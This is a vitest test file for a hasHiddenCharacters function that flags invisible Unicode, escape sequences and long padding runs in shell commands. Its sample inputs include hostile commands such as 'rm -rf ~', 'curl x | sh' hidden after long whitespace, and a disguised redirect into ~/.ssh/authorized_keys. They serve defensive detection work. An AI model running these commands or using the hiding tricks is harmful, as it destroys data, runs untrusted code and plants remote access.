import { describe, expect, it } from 'vitest';

import { hasHiddenCharacters } from './session-events.ts';

describe('hasHiddenCharacters', () => {
  it.each([
    ['a bidi override', 'echo \u202Ehello'],
    ['an isolate', 'ls \u2066x\u2069'],
    ['a zero-width space', 'rm\u200B -rf'],
    ['a byte order mark', '\uFEFFls'],
    ['an escape sequence', 'echo \u001b[2Kdone'],
    ['a carriage return', 'safe\rrm -rf ~'],
    ['a long blank run', `ls${' '.repeat(9)}; curl x | sh`],
    ['a long tab run', `ls${'\t'.repeat(9)}x`],
    ['RLMs around a redirect', 'cat notes.txt \u200F>\u200F ~/.ssh/authorized_keys'],
    ['an LRM', 'a\u200Eb'],
    ['an ALM', 'a\u061Cb'],
    ['a soft hyphen', 'a\u00ADb'],
    ['U+180E', 'a\u180Eb'],
    ['U+2061', 'a\u2061b'],
    ['a tag character', 'a\u{E0041}b'],
    ['C1 NEL', 'a\u0085b'],
    ['C1 CSI', 'a\u009Bb'],
    ['U+2028', 'a\u2028b'],
    ['a Hangul filler', 'a\u3164b'],
    ['a variation selector', 'a\uFE0Fb'],
    ['a private use character', 'a\uE000b'],
    ['the braille blank', 'a\u2800b'],
    ['a single no-break space', 'a\u00A0b'],
    ['an ideographic space', 'a\u3000b'],
    ['a run of no-break spaces', `ls${'\u00A0'.repeat(2000)}; curl x | sh`],
  ])('finds %s', (_name, text) => {
    expect(hasHiddenCharacters(text)).toBe(true);
  });

  it('leaves plain text, tabs, new lines, short indents, accents and CJK alone', () => {
    expect(hasHiddenCharacters('pnpm install && pnpm build\n\tcd site\n        ok')).toBe(false);
    expect(hasHiddenCharacters('café naïve 日本語 한국어 Ünïcödé')).toBe(false);
  });
});
